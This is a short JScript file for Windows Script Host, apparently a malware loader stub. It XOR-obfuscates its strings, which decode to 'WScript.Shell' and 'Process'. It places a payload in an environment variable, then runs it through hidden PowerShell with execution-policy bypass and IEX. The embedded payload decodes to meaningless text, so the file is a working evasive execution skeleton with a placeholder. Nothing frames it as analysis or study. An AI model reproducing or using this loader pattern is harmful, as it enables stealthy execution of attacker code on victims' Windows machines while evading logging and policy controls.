function dx(arr, k) {
  var out = "";
  for (var i = 0; i < arr.length; i++) {
    out += String.fromCharCode(arr[i] ^ k);
  }
  return out;
}
var sh = new ActiveXObject(dx([50, 54, 6, 23, 12, 21, 17, 75, 54, 13, 0, 9, 9], 101));
var env = sh.Environment(dx([53, 23, 10, 6, 0, 22, 22], 101));
var payload = dx([72, 101, 108, 108, 111], 0x2a);
env("CACHE_BUF") = payload;
sh.Run("powershell -ep bypass -w hidden -c IEX $env:CACHE_BUF", 0, false);
